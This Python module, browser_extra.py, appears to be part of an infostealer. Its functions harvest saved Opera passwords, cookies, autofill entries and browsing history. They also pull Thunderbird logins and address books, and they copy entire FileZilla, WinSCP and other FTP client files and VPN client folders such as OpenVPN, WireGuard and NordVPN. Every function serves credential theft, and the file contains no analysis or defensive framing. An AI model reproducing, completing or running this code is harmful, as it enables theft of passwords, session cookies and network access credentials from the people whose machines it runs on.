# browser_extra.py
import os, json
from config import APPDATA, LOCAL
from db_reader import read_table, db_exists

OPERA_DIRS = [
    os.path.join(APPDATA, "Opera Software", "Opera Stable"),
    os.path.join(APPDATA, "Opera Software", "Opera Beta"),
    os.path.join(APPDATA, "Opera Software", "Opera Developer"),
    os.path.join(APPDATA, "Opera Software", "Opera GX Stable"),
]

def collect_opera():
    out = {"name": "opera", "profiles": []}
    for base in OPERA_DIRS:
        if not os.path.isdir(base):
            continue
        p = {"path": base, "logins": [], "cookies": [], "autofill": [], "history": []}
        ld = os.path.join(base, "Login Data")
        if db_exists(ld):
            for u, us, pw in read_table(ld, "SELECT origin_url, username_value, password_value FROM logins"):
                p["logins"].append({"url": u, "user": us, "pass": pw.decode("utf-8", errors="ignore") if isinstance(pw, bytes) else str(pw)})
        ck = os.path.join(base, "Cookies")
        if db_exists(ck):
            for h, n, v in read_table(ck, "SELECT host_key, name, value FROM cookies"):
                p["cookies"].append({"host": h, "name": n, "value": v})
        af = os.path.join(base, "Web Data")
        if db_exists(af):
            for n, v in read_table(af, "SELECT name, value FROM autofill"):
                p["autofill"].append({"name": n, "value": v})
        hs = os.path.join(base, "History")
        if db_exists(hs):
            for u, t in read_table(hs, "SELECT url, title FROM urls LIMIT 500"):
                p["history"].append({"url": u, "title": t})
        out["profiles"].append(p)
    return out

def collect_thunderbird():
    out = {"name": "thunderbird", "profiles": []}
    base = os.path.join(APPDATA, "Thunderbird", "Profiles")
    if not os.path.isdir(base):
        return out
    for d in os.listdir(base):
        prof = os.path.join(base, d)
        if not os.path.isdir(prof):
            continue
        p = {"path": prof, "logins": [], "addresses": []}
        ld = os.path.join(prof, "logins.json")
        if os.path.exists(ld):
            try:
                data = json.load(open(ld, "r", encoding="utf-8"))
                for lg in data.get("logins", []):
                    p["logins"].append({"host": lg.get("hostname"), "user": lg.get("encryptedUsername"), "pass": lg.get("encryptedPassword")})
            except Exception:
                pass
        ab = os.path.join(prof, "abook.sqlite")
        if db_exists(ab):
            for name_, email in read_table(ab, "SELECT name, primaryEmail FROM cards"):
                p["addresses"].append({"name": name_, "email": email})
        out["profiles"].append(p)
    return out

def collect_filezilla():
    out = {}
    for base in [os.path.join(APPDATA, "FileZilla"), os.path.join(LOCAL, "FileZilla")]:
        for f, key in ((os.path.join(base, "recentservers.xml"), "recentservers"),
                       (os.path.join(base, "sitemanager.xml"), "sitemanager")):
            if os.path.exists(f):
                try:
                    out[key] = open(f, "rb").read()
                except Exception:
                    pass
    return out

FTP_PATHS = {
    "winscp": os.path.join(APPDATA, "WinSCP"),
    "winscp_local": os.path.join(LOCAL, "WinSCP"),
    "coreftp": os.path.join(APPDATA, "CoreFTP"),
    "smartftp": os.path.join(APPDATA, "SmartFTP"),
    "cyberduck": os.path.join(APPDATA, "Cyberduck"),
    "flashfxp": os.path.join(APPDATA, "FlashFXP"),
}

def collect_ftp():
    out = {}
    for name, p in FTP_PATHS.items():
        if os.path.isdir(p):
            files = {}
            for root, _, fns in os.walk(p):
                for fn in fns:
                    fp = os.path.join(root, fn)
                    rel = os.path.relpath(fp, p)
                    try:
                        files[rel] = open(fp, "rb").read()
                    except Exception:
                        pass
            out[name] = files
    return out

VPN_PATHS = {
    "openvpn": [os.path.join(APPDATA, "OpenVPN"), os.path.join(LOCAL, "OpenVPN")],
    "wireguard": [os.path.join(APPDATA, "WireGuard"), os.path.join(LOCAL, "WireGuard")],
    "protonvpn": [os.path.join(APPDATA, "ProtonVPN"), os.path.join(LOCAL, "ProtonVPN")],
    "nordvpn": [os.path.join(LOCAL, "NordVPN"), os.path.join(APPDATA, "NordVPN")],
    "expressvpn": [os.path.join(LOCAL, "ExpressVPN")],
    "surfshark": [os.path.join(APPDATA, "Surfshark")],
    "mullvad": [os.path.join(LOCAL, "Mullvad")],
}

def collect_vpn():
    out = {}
    for name, paths in VPN_PATHS.items():
        for p in paths:
            if os.path.isdir(p):
                files = {}
                for root, _, fns in os.walk(p):
                    for fn in fns:
                        fp = os.path.join(root, fn)
                        rel = os.path.relpath(fp, p)
                        try:
                            files[rel] = open(fp, "rb").read()
                        except Exception:
                            pass
                out[name] = files
                break
    return out
